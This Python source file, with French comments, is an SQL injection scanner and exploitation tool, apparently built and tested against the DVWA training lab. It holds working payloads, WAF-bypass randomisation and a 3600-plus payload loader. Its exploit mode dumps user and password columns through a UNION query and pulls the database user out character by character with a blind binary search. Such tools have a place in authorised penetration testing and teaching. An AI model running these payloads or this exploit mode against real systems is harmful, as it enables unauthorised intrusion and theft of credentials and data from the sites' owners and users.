#!/usr/bin/env python3
"""
sqli_scanner.py - Classe principale (Orchestrateur)
Scanner SQLi professionnel avec detection multi-vecteurs
"""
import time
import re
from typing import List, Dict, Optional, Tuple
from colorama import Fore, Style, init
from concurrent.futures import ThreadPoolExecutor, as_completed
import socket

from config import ScannerConfig
from sqli_payloads import PayloadManager
from sqli_analyzer import ResponseAnalyzer
from sqli_reporter import ReportGenerator
from payload_loader import PayloadLoader  #  Loader pour 3600+ payloads

try:
    from logger import get_logger
    logger = get_logger()
except ImportError:
    get_logger = None
    logger = None

init(autoreset=True)


# Configuration pour les retries réseau
MAX_RETRIES = 3
RETRY_DELAY = 1  # secondes


class SQLiScanner:
    """
    Scanner SQL Injection professionnel.
    Architecture modulaire avec détection error/boolean/union/time-based.
    """

    def __init__(self, engine, aggressive: bool = False,
                 exploit: bool = False, parallel: bool = False):
        """
        Args:
            engine: Moteur HTTP existant (build_url, get, get_baseline)
            aggressive: Mode agressif (plus de payloads)
            exploit: Tenter l'exploitation (version, database)
            parallel: Exécution parallèle des payloads
        """
        self.engine = engine
        self.aggressive = aggressive
        self.exploit = exploit
        self.parallel = parallel

        # Composants
        self.payload_manager = PayloadManager(aggressive)
        self.analyzer = ResponseAnalyzer()
        self.reporter = ReportGenerator()
        self.payload_loader = PayloadLoader()  #  3600+ payloads externes

        # Configuration
        self._timeout = getattr(engine, 'request_timeout', ScannerConfig.REQUEST_TIMEOUT)
        self._baseline = None
        self._baseline_times = []

        # Statistiques
        self._requests_count = 0
        self._start_time = None
        self._max_findings_per_param = 200 if aggressive else 25
        self._backend_hint = None

    def _extract_visible_text(self, text: str) -> str:
        """Extrait le texte visible (sans tags) pour capture utile."""
        if not text:
            return ''
        # Supprimer scripts/styles
        text = re.sub(r'<script[^>]*>.*?</script>', ' ', text, flags=re.I | re.S)
        text = re.sub(r'<style[^>]*>.*?</style>', ' ', text, flags=re.I | re.S)
        # Supprimer tags
        text = re.sub(r'<[^>]+>', ' ', text)
        return ' '.join(text.split())

    def _extract_page_snippet(self, text: str, max_len: int = 800) -> str:
        """Extrait un snippet ASCII pour eviter les erreurs d'encodage Windows."""
        if not text:
            return ''
        cleaned = self._extract_visible_text(text)
        snippet = cleaned[:max_len]
        return snippet.encode('ascii', 'ignore').decode('ascii')

    def _extract_dvwa_rows(self, text: str) -> List[str]:
        """Extrait les lignes First name / Surname si presentes."""
        rows = []
        for m in re.finditer(r'First name:\s*([^<\n]+).*?Surname:\s*([^<\n]+)', text, re.I | re.S):
            rows.append(f"{m.group(1).strip()} {m.group(2).strip()}")
        return rows

    # ==========================================================================
    # INITIALISATION
    # ==========================================================================
    def _initialize_scan(self, target: str):
        """Initialise le scan avec baseline et vérifications."""
        self._start_time = time.time()
        self.reporter.set_target(target)

        print(f"\n{Fore.CYAN}[] Initialisation du scan...{Style.RESET_ALL}")

        # Récupérer baseline
        try:
            self._baseline = self.engine.get_baseline()
            self._collect_baseline_times()
            print(f"  {Fore.GREEN}[OK]{Style.RESET_ALL} Baseline capturée")
        except Exception as e:
            print(f"  {Fore.RED}[X]{Style.RESET_ALL} Échec baseline: {e}")
            self._baseline = None

        # Vérifier WAF
        if self._baseline:
            waf_detected, waf_reason = self.analyzer.detect_waf(
                self._baseline.text,
                self._baseline.status_code
            )
            if waf_detected:
                print(f"  {Fore.YELLOW}[!]{Style.RESET_ALL} WAF détecté: {waf_reason}")

        # Vérifier redirection login (désactivé - trop de faux positifs)
        # if self._baseline:
        #     if self.analyzer.detect_redirect_to_login(
        #             self._baseline.text,
        #             self.engine.base_url
        #     ):
        #         print(f"  {Fore.RED}[X]{Style.RESET_ALL} Redirection login détectée - Session requise")
        #         return False

        return True

    def _collect_baseline_times(self, count: int = 3):
        """Collecte plusieurs temps de réponse pour baseline time-based."""
        self._baseline_times = []
        for _ in range(count):
            try:
                start = time.time()
                self.engine.get(self.engine.base_url, timeout=self._timeout)
                elapsed = time.time() - start
                self._baseline_times.append(elapsed)
            except:
                pass

        if self._baseline_times:
            self._baseline_avg = sum(self._baseline_times) / len(self._baseline_times)
        else:
            self._baseline_avg = 1.0

    # ==========================================================================
    # SCAN PRINCIPAL
    # ==========================================================================
    def scan(self, params: List[str] = None) -> List[Dict]:
        """
        Lance le scan SQLi sur les paramètres spécifiés.

        Args:
            params: Liste des paramètres à tester

        Returns:
            Liste des vulnérabilités détectées
        """
        params = params or []
        vulnerabilities = []

        print(f"\n{Fore.RED}[ SQL INJECTION SCANNER]{Style.RESET_ALL}")
        print(f"  Cible: {self.engine.base_url}")
        print(f"  Paramètres: {len(params)}")
        print(f"  Mode: {'Agressif' if self.aggressive else 'Standard'}")
        print(f"  Exploitation: {'Oui' if self.exploit else 'Non'}")
        print(f"  Parallèle: {'Oui' if self.parallel else 'Non'}")

        # Initialisation
        if not self._initialize_scan(self.engine.base_url):
            print(f"\n{Fore.RED}[!] Scan aborté - Prérequis non satisfaits{Style.RESET_ALL}")
            return vulnerabilities

        # Payloads par catégorie (ordre optimal)
        payload_categories = self.payload_manager.get_all_payloads_ordered()

        #  Fusionner avec les payloads externes (3600+)
        if self.aggressive:
            print(f"\n{Fore.YELLOW}[] Mode agressif : Chargement des 3600+ payloads externes{Style.RESET_ALL}")

            # Ajouter les payloads externes par catégorie
            external_payloads = {
                'error_based': self.payload_loader.get_payloads('error'),
                'boolean_based': self.payload_loader.get_payloads('boolean'),
                'union_based': self.payload_loader.get_payloads('union'),
                'time_based': self.payload_loader.get_payloads('time'),
            }

            # Fusionner sans doublons
            for category, external in external_payloads.items():
                if category in payload_categories:
                    existing = set(payload_categories[category])
                    for payload in external:
                        if payload not in existing:
                            payload_categories[category].append(payload)

            # Ajouter les payloads WAF bypass
            waf_payloads = self.payload_loader.get_payloads('waf_bypass')
            for category in payload_categories:
                existing = set(payload_categories[category])
                for payload in waf_payloads:
                    if payload not in existing:
                        payload_categories[category].append(payload)

        total_payloads = sum(len(p) for p in payload_categories.values())
        print(f"\n{Fore.WHITE}Payloads chargés: {total_payloads}{Style.RESET_ALL}")
        if self.aggressive:
            print(f"  {Fore.GREEN}[OK]{Style.RESET_ALL} Payloads internes + externes fusionnés")

        # Scanner chaque paramètre
        for i, param in enumerate(params, 1):
            print(f"\n{Fore.BLUE}-> Test parametre {i}/{len(params)}: {Fore.YELLOW}{param}{Style.RESET_ALL}")
            print(f"  {Fore.CYAN}[INFO]{Style.RESET_ALL} Test de {total_payloads} payloads...")

            vulns = self._scan_parameter(param, payload_categories)

            if vulns:
                for vuln in vulns:
                    # Exploitation si activé
                    if self.exploit:
                        vuln = self._run_exploitation(param, vuln)

                    vulnerabilities.append(vuln)
                    self.reporter.add_vulnerability(vuln)
                    self._print_vuln(vuln)
            else:
                print(f"  {Fore.GREEN}[OK]{Style.RESET_ALL} Aucune vulnerabilite detectee")

        # Rapport final
        self._print_summary(vulnerabilities)

        return vulnerabilities

    def _filter_payloads_for_backend(self, payloads: List[str], backend: Optional[str]) -> List[str]:
        """Filtre les payloads selon le backend detecte pour reduire le bruit."""
        if not backend:
            return payloads
        backend = backend.lower()
        keywords = {
            'mysql': ['sleep(', 'benchmark(', 'information_schema', 'database()', 'user()', 'version()', 'concat'],
            'postgresql': ['pg_sleep', 'current_database', 'current_user', 'version()'],
            'mssql': ['@@version', 'waitfor', 'sys.', 'db_name', 'host_name'],
            'oracle': ['dual', 'rownum', 'dbms_', 'utl_'],
            'sqlite': ['sqlite_', 'sqlite_version'],
        }
        terms = keywords.get(backend, [])
        if not terms:
            return payloads
        filtered = [p for p in payloads if any(t in p.lower() for t in terms)]
        return filtered or payloads

    def _build_boolean_pairs(self, payloads: List[str], max_pairs: int = 20) -> List[Tuple[str, str]]:
        """Construit des paires TRUE/FALSE a partir des payloads disponibles avec valeurs randomisees."""
        import random
        pairs: List[Tuple[str, str]] = []
        for p in payloads:
            # Randomisation pour eviter les signatures WAF (ex: 1=1 bloqué)
            r1 = random.randint(100, 999)
            r2 = random.randint(100, 999)
            while r1 == r2:
                r2 = random.randint(100, 999)
                
            if "1=1" in p:
                pairs.append((p.replace("1=1", f"{r1}={r1}"), p.replace("1=1", f"{r1}={r2}")))
            elif "'1'='1" in p:
                pairs.append((p.replace("'1'='1", f"'{r1}'='{r1}"), p.replace("'1'='1", f"'{r1}'='{r2}")))
            elif "true" in p.lower():
                 pairs.append((p, p.lower().replace("true", "false")))
                 
            if len(pairs) >= max_pairs:
                break
        return pairs

    def _scan_parameter(self, param: str, categories: Dict) -> List[Dict]:
        """
        Scanne un parametre avec les catégories les plus efficaces en premier.
        Arrête si une vulnérabilité est trouvée (mode rapide).
        """
        findings = []

        # Mode rapide : tester les catégories les plus efficaces d'abord
        print(f"  {Fore.YELLOW}[FAST]{Style.RESET_ALL} Test des payloads les plus efficaces...")
        
        # 1. Error-Based (plus rapide et plus fiable)
        print(f"  {Fore.CYAN}→{Style.RESET_ALL} Error-based ({len(categories['error_based'])} payloads)")
        error_findings = self._check_error_based(param, categories['error_based'][:10])  # Seulement 10 payloads
        findings.extend(error_findings)

        # Si on trouve une vulnérabilité, on s'arrête (mode rapide)
        if error_findings:
            print(f"  {Fore.GREEN}[VULN]{Style.RESET_ALL} Vulnérabilité trouvée, passage au paramètre suivant")
            return findings[:self._max_findings_per_param]

        # Detecter le backend apres error-based
        if error_findings and not self._backend_hint:
            self._backend_hint = error_findings[0].get('backend')

        # Filtrer les payloads si backend detecte
        if self._backend_hint:
            categories = {
                'boolean_based': self._filter_payloads_for_backend(categories['boolean_based'], self._backend_hint)[:5],
                'union_based': self._filter_payloads_for_backend(categories['union_based'], self._backend_hint)[:5],
                'time_based': self._filter_payloads_for_backend(categories['time_based'], self._backend_hint)[:5],
                'error_based': categories['error_based'][:10],
            }
        else:
            # Mode rapide : limiter tous les payloads
            categories = {
                'boolean_based': categories['boolean_based'][:5],
                'union_based': categories['union_based'][:5],
                'time_based': categories['time_based'][:5],
                'error_based': categories['error_based'][:10],
            }

        # 2. Boolean-Based Detection (réduit)
        print(f"  {Fore.CYAN}→{Style.RESET_ALL} Boolean-based ({len(categories['boolean_based'])} payloads)")
        findings.extend(self._check_boolean_based(param, categories['boolean_based']))
        
        if findings:
            print(f"  {Fore.GREEN}[VULN]{Style.RESET_ALL} Vulnérabilité trouvée, passage au paramètre suivant")
            return findings[:self._max_findings_per_param]

        # 3. Union-Based Detection (réduit)
        print(f"  {Fore.CYAN}→{Style.RESET_ALL} Union-based ({len(categories['union_based'])} payloads)")
        findings.extend(self._check_union_based(param, categories['union_based']))
        
        if findings:
            print(f"  {Fore.GREEN}[VULN]{Style.RESET_ALL} Vulnérabilité trouvée, passage au paramètre suivant")
            return findings[:self._max_findings_per_param]

        # 4. Time-Based Detection (réduit et seulement si nécessaire)
        print(f"  {Fore.CYAN}→{Style.RESET_ALL} Time-based ({len(categories['time_based'])} payloads)")
        findings.extend(self._check_time_based(param, categories['time_based']))

        return findings[:self._max_findings_per_param]

    # ==========================================================================
    # DÉTECTION ERROR-BASED
    # ==========================================================================
    def _request_with_payload(self, param: str, payload: str):
        """
        Construit et envoie une requete (GET/POST) via le moteur avec retry automatique.

        Args:
            param: Paramètre à tester
            payload: Payload à injecter

        Returns:
            Tuple (url, response) ou (None, None) en cas d'erreur
        """
        is_json = False
        custom_headers = None
        
        if hasattr(self.engine, 'build_request') and hasattr(self.engine, 'request'):
            build_result = self.engine.build_request(param, payload)
            if len(build_result) == 5:
                method, url, data, is_json, custom_headers = build_result
            else:
                method, url, data = build_result
                
            if not url:
                return None, None
        else:
            url = self.engine.build_url(param, payload)
            if not url:
                return None, None
            method, data = 'GET', None

        # Retry automatique avec exponential backoff
        for attempt in range(MAX_RETRIES):
            try:
                if logger:
                    logger.debug(f"Tentative {attempt+1}/{MAX_RETRIES}: {method} {url}")

                if hasattr(self.engine, 'request'):
                    # Support for JSON and Headers targeting
                    try:
                        resp = self.engine.request(method, url, data=data, timeout=self._timeout, is_json=is_json, custom_headers=custom_headers)
                    except TypeError:
                        resp = self.engine.request(method, url, data=data, timeout=self._timeout)
                else:
                    resp = self.engine.get(url, timeout=self._timeout)

                if logger:
                    logger.debug(f"Réponse: {resp.status_code}")

                return url, resp

            except socket.timeout:
                error_msg = f"Timeout réseau (tentative {attempt+1}/{MAX_RETRIES}): {url}"
                if logger:
                    logger.warning(error_msg)
                if attempt < MAX_RETRIES - 1:
                    time.sleep(RETRY_DELAY * (2 ** attempt))  # Exponential backoff

            except ConnectionError as e:
                error_msg = f"Erreur connexion (tentative {attempt+1}/{MAX_RETRIES}): {e}"
                if logger:
                    logger.warning(error_msg)
                if attempt < MAX_RETRIES - 1:
                    time.sleep(RETRY_DELAY * (2 ** attempt))

            except Exception as e:
                error_msg = f"Erreur requête: {type(e).__name__}: {e}"
                if logger:
                    logger.error(error_msg)
                return None, None

        if logger:
            logger.error(f"Max retries atteint pour: {url}")
        return None, None

    def _check_error_based(self, param: str, payloads: List[str]) -> List[Dict]:
        """Detection par erreurs SQL affichees avec support du parallélisme."""
        findings = []

        if self.parallel and len(payloads) > 5:
            findings = self._check_error_based_parallel(param, payloads)
        else:
            findings = self._check_error_based_sequential(param, payloads)

        return findings

    def _check_error_based_sequential(self, param: str, payloads: List[str]) -> List[Dict]:
        """Detection error-based séquentielle"""
        findings = []
        baseline_text = self._baseline.text if self._baseline else ''
        baseline_status = self._baseline.status_code if self._baseline else 200
        for payload in payloads:
            self._requests_count += 1
            url, resp = self._request_with_payload(param, payload)
            if not resp:
                continue
            try:
                analysis = self.analyzer.analyze_error_based(
                    baseline_text,
                    resp.text,
                    baseline_status=baseline_status,
                    response_status=resp.status_code,
                )
                if analysis['is_vulnerable']:
                    vuln = ReportGenerator.format_vulnerability(
                        param=param,
                        payload=payload,
                        detection_type='error_based',
                        evidence=analysis['evidence'],
                        confidence=analysis['confidence'],
                        backend=analysis.get('backend'),
                        url=url,
                        page_excerpt=self._extract_page_snippet(resp.text)
                    )

                    findings.append(vuln)
                    if logger:
                        logger.log_vulnerability(param, 'error_based', analysis['confidence'], analysis.get('backend'))

                    if analysis.get('backend') and not self._backend_hint:
                        self._backend_hint = analysis['backend']

                    if len(findings) >= self._max_findings_per_param:
                        break
            except Exception as e:
                if logger:
                    logger.debug(f"Erreur analyse {payload}: {e}")
                continue

        return findings

    def _check_error_based_parallel(self, param: str, payloads: List[str]) -> List[Dict]:
        """Detection error-based parallélisée"""
        findings = []
        baseline_text = self._baseline.text if self._baseline else ''
        baseline_status = self._baseline.status_code if self._baseline else 200

        def test_payload(payload):
            try:
                self._requests_count += 1
                url, resp = self._request_with_payload(param, payload)
                if not resp:
                    return None

                analysis = self.analyzer.analyze_error_based(
                    baseline_text,
                    resp.text,
                    baseline_status=baseline_status,
                    response_status=resp.status_code,
                )
                if analysis['is_vulnerable']:
                    return {
                        'payload': payload,
                        'url': url,
                        'backend': analysis.get('backend'),
                        'evidence': analysis['evidence'],
                        'confidence': analysis['confidence'],
                        'response_text': resp.text
                    }
            except Exception as e:
                if logger:
                    logger.debug(f"Erreur parallèle {payload}: {e}")
            return None

        # Exécution parallèle avec moins de workers pour éviter la surcharge
        with ThreadPoolExecutor(max_workers=2) as executor:
            futures = {executor.submit(test_payload, p): p for p in payloads}

            for future in as_completed(futures):
                if len(findings) >= self._max_findings_per_param:
                    break

                result = future.result()
                if result:
                    backend = result.get('backend')
                    vuln = ReportGenerator.format_vulnerability(
                        param=param,
                        payload=result['payload'],
                        detection_type='error_based',
                        evidence=result['evidence'],
                        confidence=result.get('confidence', 'MEDIUM'),
                        backend=backend,
                        url=result['url'],
                        page_excerpt=self._extract_page_snippet(result['response_text'])
                    )
                    findings.append(vuln)
                    if logger:
                        logger.log_vulnerability(param, 'error_based', result.get('confidence', 'MEDIUM'), backend)

                    if not self._backend_hint and backend:
                        self._backend_hint = backend

        return findings

    # ==========================================================================
    # DÉTECTION BOOLEAN-BASED
    # ==========================================================================
    def _check_boolean_based(self, param: str, payloads: List[str]) -> List[Dict]:
        """Detection par comparaison TRUE vs FALSE."""
        if not self._baseline:
            return []

        findings = []
        baseline_text = self._baseline.text

        # Paires TRUE/FALSE
        boolean_pairs = [
            ("' AND 1=1--", "' AND 1=2--"),
            ("\" AND 1=1--", "\" AND 1=2--"),
            ("' AND '1'='1", "' AND '1'='2"),
        ]
        boolean_pairs.extend(self._build_boolean_pairs(payloads))

        for true_pl, false_pl in boolean_pairs:
            self._requests_count += 2
            try:
                url_true, resp_true = self._request_with_payload(param, true_pl)
                url_false, resp_false = self._request_with_payload(param, false_pl)
                if not resp_true or not resp_false:
                    continue

                result = self.analyzer.analyze_boolean_based(
                    baseline_text,
                    resp_true.text,
                    resp_false.text
                )

                if result['is_vulnerable']:
                    findings.append(ReportGenerator.format_vulnerability(
                        param=param,
                        payload=true_pl,
                        detection_type='boolean_based',
                        evidence=result['evidence'],
                        confidence=result['confidence'],
                        url=url_true,
                        page_excerpt=self._extract_page_snippet(resp_true.text)
                    ))

                    if len(findings) >= self._max_findings_per_param:
                        break
            except Exception:
                continue

        return findings

    # ==========================================================================
    # DÉTECTION UNION-BASED
    # ==========================================================================
    def _infer_union_columns(self, param: str, max_cols: int = 6) -> Optional[int]:
        """Estime le nombre de colonnes via ORDER BY."""
        for i in range(1, max_cols + 1):
            payload = f"1' ORDER BY {i}--"
            url = self.engine.build_url(param, payload)
            if not url:
                continue
            try:
                resp = self.engine.get(url, timeout=self._timeout)
                has_error, _ = self.analyzer.detect_sql_errors(resp.text)
                if has_error:
                    return i - 1 if i > 1 else None
            except Exception:
                continue
        return None

    def _build_union_marker_payload(self, columns: int) -> str:
        """Cree un payload UNION avec marqueurs visibles."""
        if columns < 2:
            return ""
        values = ["'IH_MARKER'", "'IH_MARKER2'"]
        if columns > 2:
            values.extend(["NULL"] * (columns - 2))
        return "1' UNION SELECT " + ",".join(values) + "-- -"

    def _build_union_dvwa_payload(self) -> str:
        """Payload UNION specifique DVWA (2 colonnes)."""
        # Format attendu: id=1' UNION SELECT user, password FROM users-- -
        return "1' UNION SELECT user, password FROM users-- -"

    def _check_union_based(self, param: str, payloads: List[str]) -> List[Dict]:
        """Detection par injection UNION SELECT."""
        findings = []

        columns = self._infer_union_columns(param)
        if not columns:
            columns = 2
        marker_payload = self._build_union_marker_payload(columns)
        if marker_payload:
            self._requests_count += 1
            url, resp = self._request_with_payload(param, marker_payload)
            try:
                if resp and 'IH_MARKER' in resp.text:
                    findings.append(ReportGenerator.format_vulnerability(
                        param=param,
                        payload=marker_payload,
                        detection_type='union_based',
                        evidence='Marqueur UNION detecte dans la page',
                        confidence='HIGH',
                        url=url,
                        page_excerpt=self._extract_page_snippet(resp.text)
                    ))
            except Exception:
                pass

        dvwa_payload = self._build_union_dvwa_payload()
        if dvwa_payload:
            self._requests_count += 1
            url, resp = self._request_with_payload(param, dvwa_payload)
            try:
                if resp:
                    rows = self._extract_dvwa_rows(resp.text)
                    if rows or ('First name' in resp.text or 'Surname' in resp.text):
                        evidence = 'UNION DVWA detecte (sortie visible)'
                        if rows:
                            evidence += f"; Donnees: {', '.join(rows[:5])}"
                        findings.append(ReportGenerator.format_vulnerability(
                            param=param,
                            payload=dvwa_payload,
                            detection_type='union_based',
                            evidence=evidence,
                            confidence='HIGH',
                            url=url,
                            page_excerpt=self._extract_page_snippet(resp.text)
                        ))
            except Exception:
                pass

        for payload in payloads:
            self._requests_count += 1
            url, resp = self._request_with_payload(param, payload)
            if not resp:
                continue
            try:
                result = self.analyzer.analyze_union_response(resp.text, payload)
                if result['is_vulnerable']:
                    findings.append(ReportGenerator.format_vulnerability(
                        param=param,
                        payload=payload,
                        detection_type='union_based',
                        evidence=result.get('evidence', 'UNION SELECT detecte'),
                        confidence=result.get('confidence', 'HIGH'),
                        backend=result.get('backend'),
                        url=url,
                        page_excerpt=self._extract_page_snippet(resp.text)
                    ))

                    if len(findings) >= self._max_findings_per_param:
                        break
            except Exception:
                continue

        return findings

    # ==========================================================================
    # DÉTECTION TIME-BASED
    # ==========================================================================
    def _check_time_based(self, param: str, payloads: List[str]) -> List[Dict]:
        """Detection par temps de reponse anormal (Analyse Statistique)."""
        if not self._baseline_times:
            return []

        findings = []
        
        # Calculer la moyenne et l'écart-type de la baseline
        import statistics
        baseline_avg = sum(self._baseline_times) / len(self._baseline_times)
        baseline_std = statistics.stdev(self._baseline_times) if len(self._baseline_times) > 1 else 0.5

        for payload in payloads:
            self._requests_count += 1
            url, resp = self._request_with_payload(param, payload)
            if not resp:
                continue

            try:
                # Le GET/POST est deja effectue; estimer via elapsed si dispo
                elapsed = getattr(resp, 'elapsed', None)
                if elapsed:
                    elapsed = elapsed.total_seconds()
                else:
                    elapsed = 0.0

                # Utilisation du Z-Score via detect_anomaly (fiabilité beaucoup plus haute que le treshold statique)
                is_anomalous = self.analyzer.detect_anomaly(elapsed, baseline_avg, baseline_std, threshold=3.5)
                
                # Double vérification : Doit être une anomalie statistique ET dépasser un délai minimum raisonnable
                if is_anomalous and elapsed > baseline_avg + ScannerConfig.TIME_DELAY_THRESHOLD:
                    evidence = f"Délai statistiquement élevé detecté: {elapsed:.2f}s (baseline {baseline_avg:.2f}s, std: {baseline_std:.2f})"
                    findings.append(ReportGenerator.format_vulnerability(
                        param=param,
                        payload=payload,
                        detection_type='time_based',
                        evidence=evidence,
                        confidence='HIGH',
                        url=url,
                        page_excerpt=self._extract_page_snippet(resp.text)
                    ))

                    if len(findings) >= self._max_findings_per_param:
                        break
                        
            except Exception as e:
                continue

        return findings

    # ==========================================================================
    # EXPLOITATION & EXFILTRATION DE DONNÉES
    # ==========================================================================
    def _run_exploitation(self, param: str, vuln: Dict) -> Dict:
        """Tente d'extraire des informations (version, database, et exfiltration blind)."""
        backend = vuln.get('backend', 'mysql')
        extra_data = []

        # 1. Tentative d'exploitation classique (Error / Union) si applicable
        if vuln.get('type') in ['error_based', 'union_based']:
            exploitation_payloads = self.payload_manager.get_exploitation_payloads(backend)
            for payload in exploitation_payloads[:3]:
                try:
                    url = self.engine.build_url(param, payload)
                    resp = self.engine.get(url, timeout=self._timeout)
                    if 'sql syntax' not in resp.text.lower():
                        if any(indicator in resp.text for indicator in ['5.', '10.', 'MariaDB', 'information_schema', 'database']):
                            extra_data.append(f"Extraction Rapide: {payload[:40]}...")
                            break
                except:
                    continue
                    
        # 2. Exploitation avancée en Aveugle (Blind Binary Search) si Boolean-based
        elif vuln.get('type') == 'boolean_based' and self._baseline:
            print(f"\n  {Fore.MAGENTA}[⚡] Lancement exfiltration binaire (Blind SQLi) sur le backend {backend}...{Style.RESET_ALL}")
            
            # Fonction de test injectée dans l'analyzer
            def test_blind_condition(position: int, char: str, operator: str) -> bool:
                # Construit le payload boolean dynamique (ex: AND ASCII(SUBSTRING(user(),1,1)) > 97)
                ascii_val = ord(char)
                base_payload = vuln.get('payload').replace("1=1", "1=1").replace("1=2", "1=1") # Récupérer un TRUE solide
                
                if backend == 'mysql':
                    payload = f"{base_payload} AND ASCII(SUBSTRING(user(),{position},1)) {operator} {ascii_val}--"
                elif backend == 'postgresql':
                    payload = f"{base_payload} AND ASCII(SUBSTRING(current_user,{position},1)) {operator} {ascii_val}--"
                else: 
                     return False # Fallback si backend inconnu
                     
                url, resp = self._request_with_payload(param, payload)
                if not resp:
                    return False
                    
                # Vérifier si la page retourne TRUE (similaire à la baseline)
                sim = self.analyzer.similarity_ratio(self._baseline.text, resp.text)
                return sim >= ScannerConfig.SIMILARITY_THRESHOLD_HIGH

            try:
                # Exécuter l'extraction binaire 
                charset = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789@_.-'
                extracted_user = self.analyzer.extract_blind_data_binary(test_blind_condition, charset=charset, max_length=15)
                
                if extracted_user:
                    print(f"  {Fore.GREEN}[+] Donnée exfiltrée avec succès: {extracted_user}{Style.RESET_ALL}")
                    extra_data.append(f"Exfiltration DB User (Blind): {extracted_user}")
                else:
                    print(f"  {Fore.YELLOW}[-] Exfiltration échouée ou incomplète.{Style.RESET_ALL}")
            except Exception as e:
                print(f"  {Fore.RED}[X] Erreur exfiltration: {e}{Style.RESET_ALL}")

        if extra_data:
            vuln['exploitation_data'] = ' | '.join(extra_data)

        return vuln

    # ==========================================================================
    # AFFICHAGE
    # ==========================================================================
    def _print_vuln(self, vuln: Dict):
        """Affiche une vulnerabilite detectee."""
        print(f"\n  [[VULN] SQLi CONFIRME]")
        print(f"      Parametre: {vuln.get('parameter')}")
        print(f"      Type: {vuln.get('type')}")
        print(f"      Confiance: {vuln.get('confidence')}")
        print(f"      Payload: {vuln.get('payload')}")
        print(f"      Preuve: {vuln.get('evidence')}")
        if vuln.get('backend'):
            print(f"      Backend: {vuln.get('backend')}")
        if vuln.get('page_excerpt'):
            print(f"      Extrait: {vuln.get('page_excerpt')}")

    def _print_summary(self, vulnerabilities: List[Dict]):
        """Affiche le résumé final du scan avec logging."""
        elapsed = time.time() - self._start_time if self._start_time else 0

        print(f"\n{Fore.CYAN}{'=' * 60}{Style.RESET_ALL}")
        print(f"{Fore.WHITE} RÉSUMÉ DU SCAN{Style.RESET_ALL}")
        print(f"{Fore.CYAN}{'=' * 60}{Style.RESET_ALL}")
        print(f"  Temps écoulé: {elapsed:.2f}s")
        print(f"  Requêtes envoyées: {self._requests_count}")
        print(f"  Vulnérabilités: {len(vulnerabilities)}")

        if vulnerabilities:
            high_count = sum(1 for v in vulnerabilities if v.get('confidence') == 'HIGH')
            medium_count = sum(1 for v in vulnerabilities if v.get('confidence') == 'MEDIUM')
            low_count = sum(1 for v in vulnerabilities if v.get('confidence') == 'LOW')

            print(f"  {Fore.RED}HIGH: {high_count}{Style.RESET_ALL}")
            print(f"  {Fore.YELLOW}MEDIUM: {medium_count}{Style.RESET_ALL}")
            print(f"  {Fore.GREEN}LOW: {low_count}{Style.RESET_ALL}")

        print(f"{Fore.CYAN}{'=' * 60}{Style.RESET_ALL}")

        # Log le résumé
        if logger:
            logger.log_scan_summary(self._requests_count, len(vulnerabilities), elapsed)

    # ==========================================================================
    # EXPORT RAPPORT
    # ==========================================================================
    def export_report(self, format: str = 'json', filepath: str = None) -> str:
        """Exporte le rapport dans le format spécifié."""
        if format == 'json':
            filepath = filepath or 'sqli_report.json'
            return self.reporter.export_json(filepath)
        elif format == 'html':
            filepath = filepath or 'sqli_report.html'
            return self.reporter.export_html(filepath)
        elif format == 'cli':
            self.reporter.print_cli()
            return 'cli'
        return 'unknown'

